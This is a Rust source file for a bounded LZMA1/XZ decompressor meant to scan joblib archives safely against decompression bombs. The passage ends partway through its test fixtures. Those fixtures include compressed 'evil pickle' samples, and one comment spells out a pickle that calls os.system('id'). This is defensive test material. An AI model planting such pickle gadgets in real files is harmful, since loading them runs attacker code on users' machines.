//! Pure-Rust bounded LZMA1 (`FORMAT_ALONE`) and XZ (`\xFD7zXZ\0` / LZMA2) decompressor.
//!
//! Enables zero-dependency inspection of `joblib.dump(..., compress='lzma' | 'xz')` archives
//! with strict output-size and dictionary-allocation bounds to defend against decompression
//! bombs and huge-dictionary header DoS payloads.

use crate::io_util::{read_u32_le, read_u64_le};

/// Safe upper bound on dictionary allocation (16 MiB) to defend against huge-dictionary header DoS.
///
/// Because this bounded decompressor retains decompressed output directly in the output buffer up
/// to `max_out_bytes`, no separate dictionary allocation is made based on untrusted headers; this
/// cap additionally bounds any upfront buffer reservation and dictionary window metadata.
const MAX_DICT_SIZE: usize = 16 * 1024 * 1024;

/// Maximum initial `Vec` capacity pre-allocated before streaming output (64 KiB).
const MAX_INITIAL_RESERVE: usize = 64 * 1024;

/// LZMA range-coder bit-model precision (`1 << 11 == 2048`).
const BIT_MODEL_TOTAL_BITS: u32 = 11;
const BIT_MODEL_TOTAL: u32 = 1 << BIT_MODEL_TOTAL_BITS;
const PROB_INIT: u16 = (BIT_MODEL_TOTAL / 2) as u16;
const NUM_MOVE_BITS: u32 = 5;
const TOP_VALUE: u32 = 1 << 24;

/// Minimum match length in LZMA1/LZMA2.
const MATCH_MIN_LEN: usize = 2;

/// Number of LZMA1 Markov states.
const NUM_STATES: usize = 12;

/// Maximum position states (`1 << pb`, where `pb <= 4`).
const MAX_POS_STATES: usize = 16;

/// Position-slot model constants.
const NUM_LEN_TO_POS_STATES: usize = 4;
const END_POS_MODEL_INDEX: u32 = 14;
const NUM_FULL_DISTANCES: usize = 128;
const NUM_ALIGN_BITS: usize = 4;

/// Outcome of decoding a single LZMA1 payload or LZMA2 chunk.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DecodeStatus {
    Finished,
    Truncated,
}

/// LZMA binary range decoder operating over a bounded byte slice.
struct RangeDecoder<'a> {
    data: &'a [u8],
    pos: usize,
    range: u32,
    code: u32,
}

impl<'a> RangeDecoder<'a> {
    /// Initializes a range decoder from the 5-byte LZMA range-coder prefix (`0x00` + 4 BE bytes).
    fn new(data: &'a [u8]) -> Result<Self, ()> {
        if data.len() < 5 || data[0] != 0x00 {
            return Err(());
        }
        let code = u32::from_be_bytes([data[1], data[2], data[3], data[4]]);
        Ok(Self {
            data,
            pos: 5,
            range: 0xFFFF_FFFF,
            code,
        })
    }

    #[inline]
    fn normalize(&mut self) -> Result<(), ()> {
        if self.range < TOP_VALUE {
            let b = *self.data.get(self.pos).ok_or(())?;
            self.pos += 1;
            self.range <<= 8;
            self.code = (self.code << 8) | (b as u32);
        }
        Ok(())
    }

    #[inline]
    fn decode_bit(&mut self, prob: &mut u16) -> Result<u32, ()> {
        let p = *prob as u32;
        let bound = (self.range >> BIT_MODEL_TOTAL_BITS) * p;
        let bit = if self.code < bound {
            self.range = bound;
            *prob = (p + ((BIT_MODEL_TOTAL - p) >> NUM_MOVE_BITS)) as u16;
            0
        } else {
            self.range -= bound;
            self.code -= bound;
            *prob = (p - (p >> NUM_MOVE_BITS)) as u16;
            1
        };
        self.normalize()?;
        Ok(bit)
    }

    fn decode_direct_bits(&mut self, num_bits: u32) -> Result<u32, ()> {
        let mut res = 0u32;
        for _ in 0..num_bits {
            self.range >>= 1;
            if self.code >= self.range {
                self.code -= self.range;
                res = (res << 1) | 1;
            } else {
                res <<= 1;
            }
            self.normalize()?;
        }
        Ok(res)
    }

    fn decode_bit_tree(&mut self, probs: &mut [u16], num_bits: usize) -> Result<u32, ()> {
        let mut m = 1usize;
        for _ in 0..num_bits {
            let bit = self.decode_bit(probs.get_mut(m).ok_or(())?)? as usize;
            m = (m << 1) | bit;
        }
        Ok((m - (1usize << num_bits)) as u32)
    }

    fn decode_reverse_bit_tree(
        &mut self,
        probs: &mut [u16],
        start_idx: usize,
        num_bits: usize,
    ) -> Result<u32, ()> {
        let mut m = 1usize;
        let mut symbol = 0u32;
        for i in 0..num_bits {
            let idx = start_idx.checked_add(m).ok_or(())?;
            let bit = self.decode_bit(probs.get_mut(idx).ok_or(())?)?;
            m = (m << 1) | (bit as usize);
            symbol |= bit << i;
        }
        Ok(symbol)
    }
}

/// LZMA match/rep length probability model (decodes 0-based length in `0..=271`).
struct LenDecoder {
    choice: u16,
    choice2: u16,
    low: [[u16; 8]; MAX_POS_STATES],
    mid: [[u16; 8]; MAX_POS_STATES],
    high: [u16; 256],
}

impl LenDecoder {
    fn new() -> Self {
        Self {
            choice: PROB_INIT,
            choice2: PROB_INIT,
            low: [[PROB_INIT; 8]; MAX_POS_STATES],
            mid: [[PROB_INIT; 8]; MAX_POS_STATES],
            high: [PROB_INIT; 256],
        }
    }

    fn reset(&mut self) {
        self.choice = PROB_INIT;
        self.choice2 = PROB_INIT;
        self.low = [[PROB_INIT; 8]; MAX_POS_STATES];
        self.mid = [[PROB_INIT; 8]; MAX_POS_STATES];
        self.high = [PROB_INIT; 256];
    }

    fn decode(&mut self, rc: &mut RangeDecoder<'_>, pos_state: usize) -> Result<usize, ()> {
        if rc.decode_bit(&mut self.choice)? == 0 {
            return Ok(rc.decode_bit_tree(&mut self.low[pos_state], 3)? as usize);
        }
        if rc.decode_bit(&mut self.choice2)? == 0 {
            return Ok(8 + rc.decode_bit_tree(&mut self.mid[pos_state], 3)? as usize);
        }
        Ok(16 + rc.decode_bit_tree(&mut self.high, 8)? as usize)
    }
}

/// Parsed LZMA1 `(lc, lp, pb)` properties decoded from a single properties byte (`< 225`).
#[derive(Debug, Clone, Copy)]
struct LzmaProps {
    lc: u8,
    lp: u8,
    pb: u8,
}

impl LzmaProps {
    fn from_byte(byte: u8) -> Result<Self, ()> {
        if byte >= 225 {
            return Err(());
        }
        let lc = byte % 9;
        let rem = byte / 9;
        let lp = rem % 5;
        let pb = rem / 5;
        Ok(Self { lc, lp, pb })
    }
}

/// Pure-Rust LZMA1 decoder state machine.
struct Lzma1State {
    props: LzmaProps,
    lp_mask: usize,
    pb_mask: usize,
    state: usize,
    rep0: u32,
    rep1: u32,
    rep2: u32,
    rep3: u32,
    is_match: [[u16; MAX_POS_STATES]; NUM_STATES],
    is_rep: [u16; NUM_STATES],
    is_rep_g0: [u16; NUM_STATES],
    is_rep_g1: [u16; NUM_STATES],
    is_rep_g2: [u16; NUM_STATES],
    is_rep0_long: [[u16; MAX_POS_STATES]; NUM_STATES],
    pos_slot_decoder: [[u16; 64]; NUM_LEN_TO_POS_STATES],
    pos_decoders: [u16; NUM_FULL_DISTANCES - (END_POS_MODEL_INDEX as usize) + 1],
    align_decoder: [u16; 1 << NUM_ALIGN_BITS],
    match_len_decoder: LenDecoder,
    rep_len_decoder: LenDecoder,
    lit_probs: Vec<[u16; 0x300]>,
}

impl Lzma1State {
    fn new(props: LzmaProps) -> Self {
        let num_lit = 1usize << (props.lc as usize + props.lp as usize);
        Self {
            props,
            lp_mask: (1usize << props.lp) - 1,
            pb_mask: (1usize << props.pb) - 1,
            state: 0,
            rep0: 0,
            rep1: 0,
            rep2: 0,
            rep3: 0,
            is_match: [[PROB_INIT; MAX_POS_STATES]; NUM_STATES],
            is_rep: [PROB_INIT; NUM_STATES],
            is_rep_g0: [PROB_INIT; NUM_STATES],
            is_rep_g1: [PROB_INIT; NUM_STATES],
            is_rep_g2: [PROB_INIT; NUM_STATES],
            is_rep0_long: [[PROB_INIT; MAX_POS_STATES]; NUM_STATES],
            pos_slot_decoder: [[PROB_INIT; 64]; NUM_LEN_TO_POS_STATES],
            pos_decoders: [PROB_INIT; NUM_FULL_DISTANCES - (END_POS_MODEL_INDEX as usize) + 1],
            align_decoder: [PROB_INIT; 1 << NUM_ALIGN_BITS],
            match_len_decoder: LenDecoder::new(),
            rep_len_decoder: LenDecoder::new(),
            lit_probs: vec![[PROB_INIT; 0x300]; num_lit],
        }
    }

    fn set_props(&mut self, props: LzmaProps) {
        let num_lit = 1usize << (props.lc as usize + props.lp as usize);
        self.props = props;
        self.lp_mask = (1usize << props.lp) - 1;
        self.pb_mask = (1usize << props.pb) - 1;
        self.lit_probs.resize(num_lit, [PROB_INIT; 0x300]);
    }

    fn reset_state(&mut self) {
        self.state = 0;
        self.rep0 = 0;
        self.rep1 = 0;
        self.rep2 = 0;
        self.rep3 = 0;
        self.is_match = [[PROB_INIT; MAX_POS_STATES]; NUM_STATES];
        self.is_rep = [PROB_INIT; NUM_STATES];
        self.is_rep_g0 = [PROB_INIT; NUM_STATES];
        self.is_rep_g1 = [PROB_INIT; NUM_STATES];
        self.is_rep_g2 = [PROB_INIT; NUM_STATES];
        self.is_rep0_long = [[PROB_INIT; MAX_POS_STATES]; NUM_STATES];
        self.pos_slot_decoder = [[PROB_INIT; 64]; NUM_LEN_TO_POS_STATES];
        self.pos_decoders = [PROB_INIT; NUM_FULL_DISTANCES - (END_POS_MODEL_INDEX as usize) + 1];
        self.align_decoder = [PROB_INIT; 1 << NUM_ALIGN_BITS];
        self.match_len_decoder.reset();
        self.rep_len_decoder.reset();
        for slot in &mut self.lit_probs {
            *slot = [PROB_INIT; 0x300];
        }
    }

    fn decode_literal(
        &mut self,
        rc: &mut RangeDecoder<'_>,
        out: &[u8],
        dict_start: usize,
    ) -> Result<u8, ()> {
        let dict_pos = out.len() - dict_start;
        let prev_byte = if dict_pos > 0 { out[out.len() - 1] } else { 0 };
        let lc = self.props.lc as usize;
        let lit_state = ((dict_pos & self.lp_mask) << lc) + ((prev_byte as usize) >> (8usize - lc));
        let probs = self.lit_probs.get_mut(lit_state).ok_or(())?;

        let mut symbol = 1usize;
        if self.state >= 7 {
            let copy_dist = (self.rep0 as usize).checked_add(1).ok_or(())?;
            if copy_dist > dict_pos {
                return Err(());
            }
            let mut match_byte = out[out.len() - copy_dist] as usize;
            while symbol < 0x100 {
                let match_bit = (match_byte >> 7) & 1;
                match_byte <<= 1;
                let bit = rc.decode_bit(&mut probs[((1 + match_bit) << 8) + symbol])? as usize;
                symbol = (symbol << 1) | bit;
                if match_bit != bit {
                    break;
                }
            }
        }
        while symbol < 0x100 {
            let bit = rc.decode_bit(&mut probs[symbol])? as usize;
            symbol = (symbol << 1) | bit;
        }
        Ok((symbol - 0x100) as u8)
    }

    fn decode_distance(
        &mut self,
        rc: &mut RangeDecoder<'_>,
        len_zero_based: usize,
    ) -> Result<u32, ()> {
        let len_state = len_zero_based.min(NUM_LEN_TO_POS_STATES - 1);
        let pos_slot = rc.decode_bit_tree(&mut self.pos_slot_decoder[len_state], 6)?;
        if pos_slot < 4 {
            return Ok(pos_slot);
        }
        let num_direct_bits = (pos_slot >> 1) - 1;
        let mut dist = (2u32 | (pos_slot & 1)) << num_direct_bits;
        if pos_slot < END_POS_MODEL_INDEX {
            let start_idx = (dist - pos_slot) as usize;
            dist += rc.decode_reverse_bit_tree(
                &mut self.pos_decoders,
                start_idx,
                num_direct_bits as usize,
            )?;
        } else {
            dist +=
                rc.decode_direct_bits(num_direct_bits - NUM_ALIGN_BITS as u32)? << NUM_ALIGN_BITS;
            dist += rc.decode_reverse_bit_tree(&mut self.align_decoder, 0, NUM_ALIGN_BITS)?;
        }
        Ok(dist)
    }

    /// Decodes LZMA1 symbols into `out` until `target_written` bytes are emitted, an allowed
    /// end-of-payload marker is reached, or `out.len()` would exceed `max_out_bytes`.
    #[allow(clippy::too_many_arguments)]
    fn decode_into(
        &mut self,
        rc: &mut RangeDecoder<'_>,
        out: &mut Vec<u8>,
        dict_start: usize,
        dict_size: usize,
        target_written: Option<u64>,
        allow_eos_marker: bool,
        max_out_bytes: usize,
    ) -> Result<DecodeStatus, ()> {
        let mut written: u64 = 0;

        loop {
            if let Some(target) = target_written {
                if written >= target {
                    return Ok(DecodeStatus::Finished);
                }
                if out.len() >= max_out_bytes {
                    return Ok(DecodeStatus::Truncated);
                }
            }

            let dict_pos = out.len() - dict_start;
            let pos_state = dict_pos & self.pb_mask;

            if rc.decode_bit(&mut self.is_match[self.state][pos_state])? == 0 {
                let lit = self.decode_literal(rc, out, dict_start)?;
                if out.len() >= max_out_bytes {
                    return Ok(DecodeStatus::Truncated);
                }
                out.push(lit);
                written += 1;
                self.state = if self.state < 4 {
                    0
                } else if self.state < 10 {
                    self.state - 3
                } else {
                    self.state - 6
                };
                continue;
            }

            let match_len: usize;
            if rc.decode_bit(&mut self.is_rep[self.state])? == 0 {
                // Simple match
                let len0 = self.match_len_decoder.decode(rc, pos_state)?;
                let dist = self.decode_distance(rc, len0)?;
                if dist == 0xFFFF_FFFF {
                    if allow_eos_marker {
                        return Ok(DecodeStatus::Finished);
                    }
                    return Err(());
                }
                self.rep3 = self.rep2;
                self.rep2 = self.rep1;
                self.rep1 = self.rep0;
                self.rep0 = dist;
                self.state = if self.state < 7 { 7 } else { 10 };
                match_len = len0 + MATCH_MIN_LEN;
            } else {
                // Repeated-distance match (requires at least 1 byte in active dictionary)
                if dict_pos == 0 {
                    return Err(());
                }
                if rc.decode_bit(&mut self.is_rep_g0[self.state])? == 0 {
                    if rc.decode_bit(&mut self.is_rep0_long[self.state][pos_state])? == 0 {
                        // Short rep (length 1)
                        self.state = if self.state < 7 { 9 } else { 11 };
                        match_len = 1;
                    } else {
                        let len0 = self.rep_len_decoder.decode(rc, pos_state)?;
                        self.state = if self.state < 7 { 8 } else { 11 };
                        match_len = len0 + MATCH_MIN_LEN;
                    }
                } else {
                    let dist = if rc.decode_bit(&mut self.is_rep_g1[self.state])? == 0 {
                        self.rep1
                    } else if rc.decode_bit(&mut self.is_rep_g2[self.state])? == 0 {
                        let d = self.rep2;
                        self.rep2 = self.rep1;
                        d
                    } else {
                        let d = self.rep3;
                        self.rep3 = self.rep2;
                        self.rep2 = self.rep1;
                        d
                    };
                    self.rep1 = self.rep0;
                    self.rep0 = dist;
                    let len0 = self.rep_len_decoder.decode(rc, pos_state)?;
                    self.state = if self.state < 7 { 8 } else { 11 };
                    match_len = len0 + MATCH_MIN_LEN;
                }
            }

            let copy_dist = (self.rep0 as usize).checked_add(1).ok_or(())?;
            if copy_dist > dict_pos || copy_dist > dict_size {
                return Err(());
            }
            if let Some(target) = target_written {
                if (match_len as u64) > target - written {
                    return Err(());
                }
            }

            // Copy byte-by-byte to support overlapping RLE-style matches (`copy_dist < match_len`).
            for _ in 0..match_len {
                if out.len() >= max_out_bytes {
                    return Ok(DecodeStatus::Truncated);
                }
                let b = out[out.len() - copy_dist];
                out.push(b);
                written += 1;
            }
        }
    }
}

/// Decodes an LZMA2 chunk sequence inside an XZ block, returning `(bytes_consumed, truncated)`.
fn decode_lzma2_block(
    data: &[u8],
    dict_size: usize,
    out: &mut Vec<u8>,
    max_out_bytes: usize,
) -> Result<(usize, bool), ()> {
    let mut pos = 0usize;
    let mut dict_start = out.len();
    let mut need_dict_reset = true;
    let mut need_props = true;
    // Start with minimal default props (`0x00`: lc=0, lp=0, pb=0 -> 1 lit state) until first chunk sets real props.
    let mut lzma = Lzma1State::new(LzmaProps {
        lc: 0,
        lp: 0,
        pb: 0,
    });

    loop {
        let ctrl = *data.get(pos).ok_or(())?;
        pos += 1;

        if ctrl == 0x00 {
            return Ok((pos, false));
        }

        if ctrl == 0x01 || ctrl == 0x02 {
            // Uncompressed chunk: 0x01 resets dictionary, 0x02 retains dictionary.
            if ctrl == 0x01 {
                dict_start = out.len();
                need_dict_reset = false;
            } else if need_dict_reset {
                return Err(());
            }
            let hi = *data.get(pos).ok_or(())? as usize;
            let lo = *data.get(pos + 1).ok_or(())? as usize;
            pos += 2;
            let uncomp_len = ((hi << 8) | lo) + 1;
            let end = pos.checked_add(uncomp_len).ok_or(())?;
            let chunk = data.get(pos..end).ok_or(())?;
            pos = end;

            let remaining_cap = max_out_bytes.saturating_sub(out.len());
            if uncomp_len > remaining_cap {
                out.extend_from_slice(&chunk[..remaining_cap]);
                return Ok((pos, true));
            }
            out.extend_from_slice(chunk);
            continue;
        }

        if ctrl < 0x80 {
            return Err(());
        }

        // LZMA1 compressed chunk (`0x80..=0xFF`).
        let reset_mode = (ctrl >> 5) & 0x03;
        let u_hi = (ctrl & 0x1F) as usize;
        let u_mid = *data.get(pos).ok_or(())? as usize;
        let u_lo = *data.get(pos + 1).ok_or(())? as usize;
        let c_hi = *data.get(pos + 2).ok_or(())? as usize;
        let c_lo = *data.get(pos + 3).ok_or(())? as usize;
        pos += 4;

        let uncomp_len = ((u_hi << 16) | (u_mid << 8) | u_lo) + 1;
        let comp_len = ((c_hi << 8) | c_lo) + 1;

        if reset_mode >= 2 {
            let prop_byte = *data.get(pos).ok_or(())?;
            pos += 1;
            let props = LzmaProps::from_byte(prop_byte)?;
            // Per the LZMA2 specification, `lc + lp` must be <= 4.
            if props.lc + props.lp > 4 {
                return Err(());
            }
            lzma.set_props(props);
            need_props = false;
        } else if need_props {
            return Err(());
        }

        if reset_mode == 3 {
            dict_start = out.len();
            need_dict_reset = false;
        } else if need_dict_reset {
            return Err(());
        }

        if reset_mode >= 1 {
            lzma.reset_state();
        }

        let comp_end = pos.checked_add(comp_len).ok_or(())?;
        let comp_slice = data.get(pos..comp_end).ok_or(())?;
        pos = comp_end;

        let mut rc = RangeDecoder::new(comp_slice)?;
        match lzma.decode_into(
            &mut rc,
            out,
            dict_start,
            dict_size,
            Some(uncomp_len as u64),
            false,
            max_out_bytes,
        )? {
            DecodeStatus::Finished => {
                if rc.code != 0 || rc.pos != comp_slice.len() {
                    return Err(());
                }
            }
            DecodeStatus::Truncated => {
                return Ok((pos, true));
            }
        }
    }
}

/// Reads an XZ Variable-Length Integer (1..=9 bytes, little-endian base-128).
fn read_xz_vli(data: &[u8], pos: &mut usize) -> Option<u64> {
    let mut val = 0u64;
    for i in 0..9 {
        let b = *data.get(*pos)?;
        *pos += 1;
        val |= ((b & 0x7F) as u64) << (i * 7);
        if (b & 0x80) == 0 {
            return Some(val);
        }
    }
    None
}

/// Maps XZ Stream Flag check-type nibble to the byte length of each block's integrity Check field.
fn xz_check_size(check_type: u8) -> Option<usize> {
    match check_type {
        0x00 => Some(0),  // None
        0x01 => Some(4),  // CRC32
        0x04 => Some(8),  // CRC64
        0x0A => Some(32), // SHA-256
        _ => None,
    }
}

/// Decodes the LZMA2 1-byte dictionary property (`0..=40`) into an effective dictionary size,
/// safely clamped so huge-dictionary headers never trigger excessive allocation.
fn decode_lzma2_dict_size(prop: u8) -> Option<usize> {
    if prop > 40 {
        return None;
    }
    let raw: u64 = if prop == 40 {
        0xFFFF_FFFF
    } else {
        let base = 2u64 | u64::from(prop & 1);
        base << (u32::from(prop / 2) + 11)
    };
    Some((raw as usize).clamp(4096, MAX_DICT_SIZE))
}

/// Decompresses an XZ (`.xz`) container stream up to `max_out_bytes`, returning `(bytes, truncated)`.
///
/// Parses the 12-byte XZ Stream Header (`\xFD7zXZ\0` magic, stream flags, 4-byte CRC32 skip),
/// variable-length Block Headers extracting the LZMA2 filter (`0x21`) and bounded dictionary size,
/// and decodes all LZMA2 blocks (including concatenated multi-stream `.xz` archives). Returns
/// `Some((buf, true))` cleanly whenever decompressed output would exceed `max_out_bytes`.
pub fn decompress_xz_bounded(data: &[u8], max_out_bytes: usize) -> Option<(Vec<u8>, bool)> {
    const XZ_MAGIC: &[u8; 6] = b"\xFD7zXZ\0";
    if data.len() < 12 || &data[..6] != XZ_MAGIC {
        return None;
    }

    let mut out = Vec::with_capacity(max_out_bytes.min(MAX_INITIAL_RESERVE));
    let mut pos = 0usize;
    let mut decoded_any_stream = false;

    while pos < data.len() {
        // Skip 4-byte-aligned Stream Padding between concatenated XZ streams.
        if decoded_any_stream {
            while pos + 4 <= data.len() && data[pos..pos + 4] == [0, 0, 0, 0] {
                pos += 4;
            }
            if pos >= data.len() {
                break;
            }
        }

        // 1. Stream Header: 6B magic + 2B stream flags + 4B CRC32.
        if pos.checked_add(12)? > data.len() || &data[pos..pos + 6] != XZ_MAGIC {
            return if decoded_any_stream {
                Some((out, false))
            } else {
                None
            };
        }
        let flag0 = data[pos + 6];
        let flag1 = data[pos + 7];
        if flag0 != 0x00 || (flag1 & 0xF0) != 0 {
            return None;
        }
        let check_size = xz_check_size(flag1 & 0x0F)?;
        pos += 12; // Skip magic (6) + flags (2) + header CRC32 (4).

        // 2. Blocks loop until Index Indicator byte (`0x00`).
        loop {
            let encoded_hdr_size = *data.get(pos)?;
            if encoded_hdr_size == 0x00 {
                // Index section: indicator (1B) + num_records (VLI) + records + 4B pad + 4B CRC32.
                let idx_start = pos;
                pos += 1;
                let num_records = read_xz_vli(data, &mut pos)?;
                // Guard against absurd record counts in crafted indices.
                if num_records > 1_000_000 {
                    return None;
                }
                for _ in 0..num_records {
                    let _unpadded = read_xz_vli(data, &mut pos)?;
                    let _uncomp = read_xz_vli(data, &mut pos)?;
                }
                let idx_pad = (4 - ((pos - idx_start) % 4)) % 4;
                pos = pos.checked_add(idx_pad)?.checked_add(4)?; // pad + Index CRC32
                if pos > data.len() {
                    return None;
                }
                // Stream Footer: 4B CRC32 + 4B backward size + 2B flags + 2B magic ("YZ").
                if pos.checked_add(12)? > data.len() || &data[pos + 10..pos + 12] != b"YZ" {
                    return None;
                }
                pos += 12;
                decoded_any_stream = true;
                break;
            }

            let block_hdr_size = (encoded_hdr_size as usize + 1) * 4;
            let hdr_end = pos.checked_add(block_hdr_size)?;
            if block_hdr_size < 8 || hdr_end > data.len() {
                return None;
            }
            let hdr = &data[pos..hdr_end];
            let hdr_body_end = block_hdr_size - 4; // Exclude trailing 4-byte Block Header CRC32.
            let block_flags = hdr[1];
            if (block_flags & 0x3C) != 0 {
                return None;
            }
            let num_filters = (block_flags & 0x03) as usize + 1;
            let has_comp_size = (block_flags & 0x40) != 0;
            let has_uncomp_size = (block_flags & 0x80) != 0;

            let mut hpos = 2usize;
            if has_comp_size {
                let _ = read_xz_vli(&hdr[..hdr_body_end], &mut hpos)?;
            }
            if has_uncomp_size {
                let _ = read_xz_vli(&hdr[..hdr_body_end], &mut hpos)?;
            }

            // Support pure LZMA2 filter blocks (filter ID 0x21, 1-byte dictionary property).
            if num_filters != 1 {
                return None;
            }
            let filter_id = read_xz_vli(&hdr[..hdr_body_end], &mut hpos)?;
            let props_size = read_xz_vli(&hdr[..hdr_body_end], &mut hpos)? as usize;
            if filter_id != 0x21 || props_size != 1 {
                return None;
            }
            let dict_prop = *hdr.get(..hdr_body_end)?.get(hpos)?;
            hpos += 1;
            let dict_size = decode_lzma2_dict_size(dict_prop)?;
            // Remaining bytes before header CRC32 must be zero padding.
            if hdr[hpos..hdr_body_end].iter().any(|&b| b != 0) {
                return None;
            }

            pos = hdr_end;
            let (consumed, truncated) =
                decode_lzma2_block(&data[pos..], dict_size, &mut out, max_out_bytes).ok()?;
            if truncated {
                return Some((out, true));
            }

            pos = pos.checked_add(consumed)?;
            let block_pad = (4 - (consumed % 4)) % 4;
            pos = pos.checked_add(block_pad)?.checked_add(check_size)?;
            if pos > data.len() {
                return None;
            }
        }
    }

    Some((out, false))
}

/// Decompresses a raw legacy LZMA1 (`.lzma` / `FORMAT_ALONE`) stream up to `max_out_bytes`,
/// returning `(bytes, truncated)`.
///
/// Parses the 13-byte LZMA-Alone header (`props` byte, 4-byte LE dictionary size, 8-byte LE
/// uncompressed size or `u64::MAX` for EOS-terminated streams) with dictionary allocation capped
/// safely to defend against huge-dictionary header DoS. Returns `Some((buf, true))` cleanly
/// whenever decompressed output would exceed `max_out_bytes`.
pub fn decompress_lzma_alone_bounded(data: &[u8], max_out_bytes: usize) -> Option<(Vec<u8>, bool)> {
    // 13-byte header + 5-byte range-coder initialization prefix.
    if data.len() < 18 {
        return None;
    }

    let props = LzmaProps::from_byte(data[0]).ok()?;
    let raw_dict = read_u32_le(data, 1)? as usize;
    let uncomp_size = read_u64_le(data, 5)?;

    // Reject obviously bogus non-unknown sizes (> 1 TiB) while permitting u64::MAX (EOS marker).
    if uncomp_size != u64::MAX && uncomp_size > (1u64 << 40) {
        return None;
    }

    // Clamp effective dictionary window safely against huge-dictionary header DoS.
    let dict_size = raw_dict.clamp(4096, MAX_DICT_SIZE);

    let mut rc = RangeDecoder::new(&data[13..]).ok()?;
    if uncomp_size == 0 {
        return Some((Vec::new(), false));
    }

    let reserve = if uncomp_size == u64::MAX {
        max_out_bytes.min(MAX_INITIAL_RESERVE)
    } else {
        (uncomp_size as usize)
            .min(max_out_bytes)
            .min(MAX_INITIAL_RESERVE)
    };
    let mut out = Vec::with_capacity(reserve);

    let target = if uncomp_size == u64::MAX {
        None
    } else {
        Some(uncomp_size)
    };
    let mut lzma = Lzma1State::new(props);
    match lzma
        .decode_into(&mut rc, &mut out, 0, dict_size, target, true, max_out_bytes)
        .ok()?
    {
        DecodeStatus::Finished => Some((out, false)),
        DecodeStatus::Truncated => Some((out, true)),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Genuine Python `lzma.compress(payload, format=lzma.FORMAT_XZ)` for a 256-byte malicious pickle
    /// (exercises LZMA2 compressed chunk `0xE0` with props `0x5D` / `lc=3, lp=0, pb=2`).
    const EVIL_PICKLE_XZ: &[u8] = &[
        253, 55, 122, 88, 90, 0, 0, 4, 230, 214, 180, 70, 2, 0, 33, 1, 22, 0, 0, 0, 116, 47, 229,
        163, 224, 0, 255, 0, 99, 93, 0, 64, 0, 139, 37, 110, 191, 112, 248, 175, 250, 250, 24, 185,
        232, 2, 141, 60, 223, 254, 123, 120, 77, 231, 30, 123, 30, 38, 33, 36, 221, 16, 255, 71,
        54, 18, 199, 131, 98, 126, 215, 222, 138, 195, 61, 184, 212, 207, 128, 136, 235, 166, 203,
        251, 75, 106, 199, 141, 11, 232, 104, 182, 91, 254, 35, 46, 99, 28, 138, 99, 56, 165, 76,
        236, 192, 96, 220, 154, 197, 29, 197, 181, 180, 59, 49, 208, 185, 126, 138, 200, 92, 208,
        93, 64, 218, 185, 106, 97, 197, 0, 0, 0, 229, 29, 188, 95, 34, 182, 86, 84, 0, 1, 127, 128,
        2, 0, 0, 0, 208, 19, 206, 34, 177, 196, 103, 251, 2, 0, 0, 0, 0, 4, 89, 90,
    ];

    /// Genuine Python `lzma.compress(payload, format=lzma.FORMAT_ALONE)` for the same 256-byte pickle.
    const EVIL_PICKLE_ALONE: &[u8] = &[
        93, 0, 0, 128, 0, 255, 255, 255, 255, 255, 255, 255, 255, 0, 64, 0, 139, 37, 110, 191, 112,
        248, 175, 250, 250, 24, 185, 232, 2, 141, 60, 223, 254, 123, 120, 77, 231, 30, 123, 30, 38,
        33, 36, 221, 16, 255, 71, 54, 18, 199, 131, 98, 126, 215, 222, 138, 195, 61, 184, 212, 207,
        128, 136, 235, 166, 203, 251, 75, 106, 199, 141, 11, 232, 104, 182, 91, 254, 35, 46, 99,
        28, 138, 99, 56, 165, 76, 236, 192, 96, 220, 154, 197, 29, 197, 181, 180, 59, 49, 208, 185,
        126, 138, 200, 92, 208, 93, 64, 218, 185, 109, 241, 165, 161, 255, 255, 42, 156, 0, 0,
    ];

    /// Genuine Python `lzma.compress` with custom `(lc=2, lp=1, pb=1, dict_size=16384)` properties.
    const EVIL_PICKLE_ALONE_CUSTOM_PROPS: &[u8] = &[
        56, 0, 64, 0, 0, 255, 255, 255, 255, 255, 255, 255, 255, 0, 64, 0, 139, 158, 174, 73, 24,
        103, 16, 155, 14, 10, 147, 142, 84, 101, 224, 114, 169, 213, 179, 141, 60, 217, 172, 86,
        222, 2, 191, 9, 195, 5, 28, 96, 213, 34, 73, 199, 230, 148, 74, 36, 231, 183, 134, 181,
        219, 74, 117, 91, 212, 149, 70, 4, 231, 94, 5, 125, 122, 165, 199, 108, 157, 131, 52, 159,
        28, 185, 92, 59, 177, 112, 6, 38, 61, 77, 226, 69, 183, 8, 120, 89, 179, 24, 150, 186, 110,
        221, 4, 233, 26, 220, 128, 98, 20, 207, 93, 159, 55, 204, 255, 254, 80, 96, 0,
    ];

    /// Genuine Python `lzma.compress(b"\x80\x02cos\nsystem\nX\x02\x00\x00\x00id\x85R.", FORMAT_XZ)`
    /// (uses LZMA2 uncompressed chunk `0x01`).
    const SHORT_EVIL_XZ: &[u8] = &[
        253, 55, 122, 88, 90, 0, 0, 4, 230, 214, 180, 70, 2, 0, 33, 1, 22, 0, 0, 0, 116, 47, 229,
        163, 1, 0, 22, 128, 2, 99, 111, 115, 10, 115, 121, 115, 116, 101, 109, 10, 88, 2, 0, 0, 0,
        105, 100, 133, 82, 46, 0, 0, 169, 47, 240, 174, 200, 112, 252, 184, 0, 1, 47, 23, 129, 8,
        73, 177, 31, 182, 243, 125, 1, 0, 0, 0, 0, 4, 89, 90,
    ];

    /// Genuine Python `lzma.compress` for a 236-byte benign `collections.OrderedDict` pickle.
    const BENIGN_PICKLE_XZ: &[u8] = &[
        253, 55, 122, 88, 90, 0, 0, 4, 230, 214, 180, 70, 2, 0, 33, 1, 22, 0, 0, 0, 116, 47, 229,
        163, 224, 0, 235, 0, 80, 93, 0, 64, 0, 136, 20, 171, 188, 158, 246, 162, 79, 247, 114, 42,
        99, 44, 41, 147, 172, 59, 149, 32, 125, 251, 82, 62, 249, 69, 193, 229, 110, 14, 56, 80,
        249, 63, 76, 253, 30, 188, 140, 191, 209, 24, 162, 143, 46, 206, 164, 143, 213, 115, 164,
        236, 59, 21, 224, 56, 95, 221, 164, 165, 16, 100, 133, 108, 244, 95, 85, 95, 112, 155, 254,
        125, 159, 124, 165, 31, 170, 219, 0, 0, 217, 25, 172, 143, 203, 220, 191, 179, 0, 1, 108,
        236, 1, 0, 0, 0, 71, 86, 251, 233, 177, 196, 103, 251, 2, 0, 0, 0, 0, 4, 89, 90,
    ];

    /// Genuine Python `lzma.compress(..., FORMAT_ALONE)` for the same benign pickle.
    const BENIGN_PICKLE_ALONE: &[u8] = &[
